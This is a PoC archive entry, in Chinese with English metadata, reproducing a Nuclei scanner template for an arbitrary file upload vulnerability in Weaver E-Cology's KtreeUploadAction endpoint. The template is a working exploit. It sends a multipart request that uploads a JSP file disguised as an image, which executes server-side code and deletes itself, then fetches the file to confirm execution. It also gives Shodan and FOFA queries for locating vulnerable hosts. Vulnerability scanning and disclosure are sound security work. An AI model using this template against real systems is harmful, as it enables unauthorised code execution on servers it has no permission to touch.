---
title: 'weaver-ktreeuploadaction-file-upload: Weaver E-Cology KtreeUploadAction - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: Weaver E-Cology KtreeUploadAction
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-ktreeuploadaction-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/0d8P87Vc62nKAGFmBJB4IFHTs_YUtq1Tq1TBgDJDtfra_JClJwjmxEzIG9VQzw7tvEF32g1RHDKZBWdFSFpifZdPusQyuU_ofgwuLjqBNm9UZSH9yQSuSLrOGsyRxhfXbP4
references:
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/weaver/ecology/weaver-ecology-ktreeuploadaction-file-upload.yaml
- https://s4e.io/tools/weaver-e-cology-arbitrary-file-upload
- https://github.com/emadshanab/goby-poc/blob/main/Weaver-e-cology-OA-apps.ktree.servlet.KtreeUploadAction-file-upload.json
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-cology-KtreeUploadAction-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.hillstonenet.com/subscription-security-services/waf-update-service/1_2_21.html
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-ecology-ktreeuploadaction-file-upload.yaml
---

# weaver-ktreeuploadaction-file-upload: Weaver E-Cology KtreeUploadAction - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0d8P87Vc62nKAGFmBJB4IFHTs_YUtq1Tq1TBgDJDtfra_JClJwjmxEzIG9VQzw7tvEF32g1RHDKZBWdFSFpifZdPusQyuU_ofgwuLjqBNm9UZSH9yQSuSLrOGsyRxhfXbP4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Weaver E-Cology KtreeUploadAction
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a file upload vulnerability in Weaver E-Cology. An attacker can upload any file through KtreeUploadAction.jsp and further exploit it.

## PoC

```yaml
id: weaver-ktreeuploadaction-file-upload

info:
  name: Weaver E-Cology KtreeUploadAction - Arbitrary File Upload
  author: SleepingBag945
  severity: critical
  description: |
    There is a file upload vulnerability in Weaver E-Cology. An attacker can upload any file through KtreeUploadAction.jsp and further exploit it.
  reference:
    - https://buaq.net/go-117479.html
  classification:
    cpe: cpe:2.3:a:weaver:e-cology:*:*:*:*:*:*:*:*
    cwe-id: CWE-434
  metadata:
    verified: true
    max-request: 2
    shodan-query: ecology_JSessionid
    fofa-query: app="泛微-协同办公OA"
    product: e-cology
    vendor: weaver
  tags: weaver,ecology,fileupload,intrusive,vuln

variables:
  num1: "{{rand_int(40000, 50000)}}"
  num2: "{{rand_int(40000, 50000)}}"
  result: "{{to_number(num1)*to_number(num2)}}"

http:
  - raw:
      - |
        @timeout: 20s
        POST /weaver/com.weaver.formmodel.apps.ktree.servlet.KtreeUploadAction?action=image HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundarywgljfvib

        ------WebKitFormBoundarywgljfvib
        Content-Disposition: form-data; name="test"; filename="{{randstr}}.jsp"
        Content-Type: image/jpeg

        <%out.print({{num1}} * {{num2}});new java.io.File(application.getRealPath(request.getServletPath())).delete();%>
        ------WebKitFormBoundarywgljfvib--
      - |
        @timeout: 20s
        GET {{filename}} HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "status_code_1 == 200 && contains_all(body_1,'original', 'SUCCESS')"
          - "contains(body_2, '{{result}}') && status_code_2 == 200"
        condition: and

    extractors:
      - type: regex
        name: filename
        group: 1
        regex:
          - "','url':'(.*?)','title"
        internal: true
# digest: 4b0a00483046022100cb8d35a8ff6d3f23e596da053183cfa5b29c2e997d42d629f8527fd56ed5e1e2022100eb32993c34f8f95bb6e590348ccf25127d6b6483a92eefa18cccc5f9d7d13f84:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-ktreeuploadaction-file-upload-weaver-e-cology-ktreeuploadaction-arbitrary-file-uplo.yaml`](../../pocs/2025/2025_weaver-ktreeuploadaction-file-upload-weaver-e-cology-ktreeuploadaction-arbitrary-file-uplo.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-ktreeuploadaction-file-upload.yaml
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/weaver/ecology/weaver-ecology-ktreeuploadaction-file-upload.yaml
- https://s4e.io/tools/weaver-e-cology-arbitrary-file-upload
- https://github.com/emadshanab/goby-poc/blob/main/Weaver-e-cology-OA-apps.ktree.servlet.KtreeUploadAction-file-upload.json
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-cology-KtreeUploadAction-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.hillstonenet.com/subscription-security-services/waf-update-service/1_2_21.html
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-ecology-ktreeuploadaction-file-upload.yaml
